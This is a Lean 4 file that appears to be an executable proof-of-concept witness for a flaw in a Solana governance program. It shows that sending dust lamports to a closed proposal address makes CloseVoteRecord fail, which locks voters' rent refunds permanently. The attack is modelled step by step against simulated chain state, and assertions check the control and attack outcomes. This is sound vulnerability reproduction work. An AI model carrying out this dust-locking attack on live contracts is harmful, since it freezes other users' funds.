import Percolator.GovernanceModule
import LeanSVM.Verify.WitnessAuto

/-!
# Repro.GovCloseVoteRecordDustLock

Executable witness on REAL compiled `Percolator.GovernanceModule.entrypoint`:
1. Voter casts a vote on proposal `prop` (creating `VoteRecord` PDA `["govr", prop, voter]` holding
   rent lamports `1_447_680`).
2. Proposal fails to pass (`passed == 0`) and is closed permissionlessly via Op 9 (`CloseProposal`)
   at `slot >= votingEndSlot + votingPeriodSlots`. Solana garbage-collects the 0-lamport `prop`
   account (`owner = SystemProgram`, `dataLen = 0`, `lamports = 0`).
3. **Control (GC'd proposal, `lamports == 0`)**: Voter calls Op 8 (`CloseVoteRecord`). Succeeds
   (`rc = 0`), sets `voteRec.magic = DEAD_MAGIC`, and refunds `1_447_680` rent lamports to `voter`.
4. **Attack (0.00089 SOL dust transfer to `prop`)**: Attacker sends `890_880` lamports (minimum
   rent-exempt balance for a 0-byte System account; or even `1` lamport) to the closed `prop`
   pubkey. Now `prop` is System-owned with `dataLen = 0` and `lamports = 890_880 > 0`.
   Voter calls Op 8 (`CloseVoteRecord`). Fails with `GErr.badParams (709)` because
   `propGc := propLen == 0 && lamports == 0` evaluates to `false`!
   Every voter who voted on `prop` has their `VoteRecord` rent permanently locked.
-/
namespace Repro.GovCloseVoteRecordDustLock

open LeanSVM LeanSVM.Verify Percolator.GovernanceModule

abbrev govPid    : Pubkey :=
  ⟨0x474f5650524f4701, 0x0203040506070809, 0x1112131415161718, 0x2122232425262728⟩
abbrev realmKey  : Pubkey := ⟨101, 102, 103, 104⟩
abbrev propKey   : Pubkey := ⟨113, 114, 115, 116⟩
abbrev voterKey  : Pubkey := ⟨125, 126, 127, 128⟩
abbrev destKey   : Pubkey := ⟨133, 134, 135, 136⟩
/-- Canonical PDA `["govr", propKey, voterKey]` under `govPid` (bump 250). -/
abbrev voteRecKey : Pubkey :=
  ⟨0x21bf4f2661f319b8, 0x47c9bef03364146b, 0x7522df4f2e151703, 0x77465f563ba6de0a⟩

private def writeSlice (arr : Array UInt8) (off : Nat) (bs : List UInt8) : Array UInt8 :=
  match bs with
  | [] => arr
  | b :: rest => writeSlice (if off < arr.size then arr.set! off b else arr) (off + 1) rest

private def mkBytes (sz : Nat) (fs : List (Nat × List UInt8)) : ByteArray :=
  ⟨fs.foldl (fun acc (off, bs) => writeSlice acc off bs) (Array.replicate sz 0)⟩

def voteRecRent : UInt64 := 1_447_680
def zeroByteRentMin : UInt64 := 890_880

def mkRealmAcct (period : UInt64) : ChainAcct :=
  ⟨realmKey, govPid, 1_500_000, mkBytes GovRealm.size.toNat
    [ (GovRealm.magicOff.toNat, u32ToLeBytes GOV_REALM_MAGIC)
    , (GovRealm.versionOff.toNat, [1, 255])
    , (GovRealm.votingPeriodSlotsOff.toNat, u64ToLeBytes period)
    , (GovRealm.nextProposalIdOff.toNat, u64ToLeBytes 1) ], false⟩

def mkPropAcct (endSlot : UInt64) : ChainAcct :=
  ⟨propKey, govPid, 2_000_000, mkBytes GovProposal.size.toNat
    [ (GovProposal.magicOff.toNat, u32ToLeBytes GOV_PROP_MAGIC)
    , (GovProposal.passedOff.toNat, [0, 0, 0])
    , (GovProposal.realmOff.toNat, pubkeyToBytes realmKey)
    , (GovProposal.proposalIdOff.toNat, u64ToLeBytes 0)
    , (GovProposal.votingEndSlotOff.toNat, u64ToLeBytes endSlot)
    , (GovProposal.snapshotSupplyOff.toNat, u64ToLeBytes 1_000)
    , (GovProposal.yesVotesOff.toNat, u64ToLeBytes 100) ], false⟩

def mkVoteRecAcct : ChainAcct :=
  ⟨voteRecKey, govPid, voteRecRent, mkBytes VoteRecord.size.toNat
    [ (VoteRecord.magicOff.toNat, u32ToLeBytes GOV_VOTE_MAGIC)
    , (VoteRecord.votedOff.toNat, [1])
    , (VoteRecord.realmOff.toNat, pubkeyToBytes realmKey)
    , (VoteRecord.proposalIdOff.toNat, u64ToLeBytes 0)
    , (VoteRecord.voterOff.toNat, pubkeyToBytes voterKey) ], false⟩

def mkVoterAcct : ChainAcct :=
  ⟨voterKey, Pubkey.zero, 5_000_000, ByteArray.empty, false⟩

def mkDestAcct : ChainAcct :=
  ⟨destKey, Pubkey.zero, 5_000_000, ByteArray.empty, false⟩

def closePropMetas : List TxAccMeta :=
  [⟨propKey, true⟩, ⟨realmKey, false⟩, ⟨destKey, true⟩]

def closeVoteMetas : List TxAccMeta :=
  [⟨voteRecKey, true⟩, ⟨propKey, false⟩, ⟨voterKey, false⟩, ⟨destKey, true⟩]

def closePropIx : ByteArray := ⟨#[9]⟩
def closeVoteIx : ByteArray := ⟨#[8]⟩

def runGov (c : Chain) (ms : List TxAccMeta) (sg : List Pubkey) (ix : ByteArray) :
    UInt64 × Chain :=
  let (rc, sPost) := Percolator.GovernanceModule.entrypoint ACC_MEM_LO (serializeTx c ms sg ix govPid)
  (rc, if rc == 0 then commitTx c ms sg sPost else c)

/-- Step 1: Permissionless Op 9 (`CloseProposal`) succeeds at slot `150 >= 100 + 50`,
    draining `prop` lamports to `0` and stamping `DEAD_MAGIC`. -/
def preCloseChain : Chain :=
  WitnessAuto.mkChain 150 [mkRealmAcct 50, mkPropAcct 100, mkVoteRecAcct, mkVoterAcct, mkDestAcct]

def afterCloseProp : UInt64 × Chain :=
  runGov preCloseChain closePropMetas [] closePropIx

/-- Step 2 (Control): After Solana GCs the 0-lamport `prop` account (`owner = SystemProgram`,
    `data = empty`, `lamports = 0`), Op 8 (`CloseVoteRecord`) succeeds and refunds `voteRecRent`. -/
def gcPropChain : Chain :=
  WitnessAuto.mkChain 151
    [ mkRealmAcct 50
    , ⟨propKey, Pubkey.zero, 0, ByteArray.empty, false⟩
    , mkVoteRecAcct, mkVoterAcct, mkDestAcct ]

def controlCloseVote : UInt64 × Chain :=
  runGov gcPropChain closeVoteMetas [voterKey] closeVoteIx

/-- Step 3 (Attack): Attacker transfers `890_880` lamports (0-byte rent-exempt minimum) to the
    GC'd `propKey`. `prop` is now System-owned, `dataLen = 0`, `lamports = 890_880`.
    Op 8 (`CloseVoteRecord`) now FAILS with `GErr.badParams (709)`. -/
def dustFundedPropChain : Chain :=
  WitnessAuto.mkChain 151
    [ mkRealmAcct 50
    , ⟨propKey, Pubkey.zero, zeroByteRentMin, ByteArray.empty, false⟩
    , mkVoteRecAcct, mkVoterAcct, mkDestAcct ]

def attackCloseVote : UInt64 × Chain :=
  runGov dustFundedPropChain closeVoteMetas [voterKey] closeVoteIx

#eval s!"afterCloseProp={afterCloseProp.1}, controlCloseVote=({controlCloseVote.1}, destLam={(controlCloseVote.2.accts destKey).map (·.lamports)}), attackCloseVote={attackCloseVote.1}"

#guard afterCloseProp.1 == 0
#guard controlCloseVote.1 == 0
#guard (controlCloseVote.2.accts destKey).map (·.lamports) == some (5_000_000 + voteRecRent)
#guard attackCloseVote.1 == GErr.badParams

end Repro.GovCloseVoteRecordDustLock
